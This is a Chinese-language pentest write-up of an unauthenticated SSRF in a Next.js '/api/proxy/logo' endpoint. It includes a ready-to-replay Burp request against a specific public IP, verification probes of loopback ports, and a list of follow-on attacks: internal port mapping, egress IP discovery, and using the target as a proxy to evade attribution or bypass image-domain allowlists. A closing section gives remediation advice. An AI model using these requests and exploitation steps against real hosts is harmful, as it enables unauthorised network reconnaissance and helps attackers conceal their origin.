## 1. 入口与判据

- 端点：`GET /api/proxy/logo?url=<urlencoded target>`（Host 为 Next.js 实例，默认 3000）
- 鉴权：无。不带 Cookie / Authorization / x-api-key 即返回 200。
- 行为：服务端按 url 参数发起 GET，若上游 `content-type` 匹配 `image/*`，把 body + content-type 原样回传到客户端；否则返回 400。

### 判据三连

| # | 请求 | 期望回显 | 证明什么 |
|---|------|----------|----------|
| 1 | `url=http://127.0.0.1:3000/favicon.ico` | `200` `image/x-icon` `4386`，body `00 00 01 00` … `89 50 4E 47` | 服务端替客户端访问回环地址并回显 → 未鉴权 SSRF 成立 |
| 2 | `url=http://127.0.0.1:3000/login` | `400` `{"error":"Invalid content type: text/html; charset=utf-8"}` | 门禁只放 image/*，文本面读不到（影响上限） |
| 3 | `url=http://127.0.0.1:8081/actuator/health` | `500` `{"error":"Error fetching image"}` | 服务端确实向同机其他端口发出站请求 → 可做内网图片型端口探测 |

## 2. 原始请求（可直接贴进 Burp Repeater）

```
GET /api/proxy/logo?url=http%3A%2F%2F127.0.0.1%3A3000%2Ffavicon.ico HTTP/1.1
Host: 20.24.211.216:3000
User-Agent: Mozilla/5.0
Accept: */*
Connection: close
```

响应头关键部分：

```
HTTP/1.1 200 OK
content-type: image/x-icon
content-length: 4386
```

响应体前 16 字节：`00 00 01 00 01 00 10 10 00 00 01 00 20 00 68 04` —— 标准 ICO 目录项（宽高 16、位深 32、数据长度 0x0468），
后续 PNG 段以 `89 50 4E 47` 开头，说明该 favicon 是 ICO 容器内嵌 PNG。

## 3. 受限点（重要，避免误判为读文件 RCE 面）

- 只回显 `image/*`：
  - `text/html` → `400 Invalid content type: text/html; charset=utf-8`
  - `application/json` → 同理被拒
  - 因此读不到 `/actuator/env`、内部 API JSON、`.env` 文本
- 读本地文件不行：`url=file:///etc/passwd` 类协议不在 GET 抓取器支持范围内，且响应必然是 text/plain，被门禁挡掉。
- 判定误差来源：
  - 本机系统代理 → 必须 `--noproxy '*'`，否则出口不是目标看到的那个，回包被代理改写
  - 上游 3xx 跳转 → 抓取器可能跟随也可能不跟随，出现 200 + 0 字节时按「跟随后上游非图片」理解
  - 上游要鉴权返回 401/403 → 表现为 `500 Error fetching image`，与「端口不开」不可混为一谈；用「500 vs 连接错误」区分端口是否可连

## 4. 可继续走的利用方向

1. **内网图片型服务测绘**：对 127.0.0.1 / 内网网段常见端口，请求 `/favicon.ico`、`/logo.png`、`/static/logo.png`；
   `200 + image/*` 即为该端口存在 Web 服务且是图片可读。逐个端口扫，形成「端口 → 是否有 Web → 是否可读图片」三态表。
2. **代理出口 IP 侦查**：让它抓 `https://ifconfig.me/ip` 之类会返回 text 的接口不行；改抓返回 PNG 的 IP 回显服务（自建：nginx 返回 image/png 内容为来访 IP）。
   这样可拿到服务端出站 IP，判断它是否在云内网、是否能出公网。
3. **外链图片白手套**：把外部图片经目标域回源，用于溯源规避或绕过图片域名白名单（若下游系统按域名校验）。
4. **若同工程还有别的 proxy 路由**（`/api/proxy/*`、`/api/image`、`/_next/image?url=`），逐个测：`/_next/image` 通常只允许白名单 remotePatterns，
   而自研 `/api/proxy/logo` 这种往往完全没有校验 —— 这是这类 Next.js 站最常见的 SSRF 入口。

## 5. 修复视角（写报告时对应）

- 在服务端做协议白名单（仅 https）+ 主机白名单，禁止私网/回环/链路本地（127/8、10/8、172.16/12、192.168/16、169.254/16、::1）
- 关闭自动跟随重定向，或对每一跳重新校验
- 不把上游 content-type 当作安全边界（它只是功能过滤，不构成 SSRF 防护）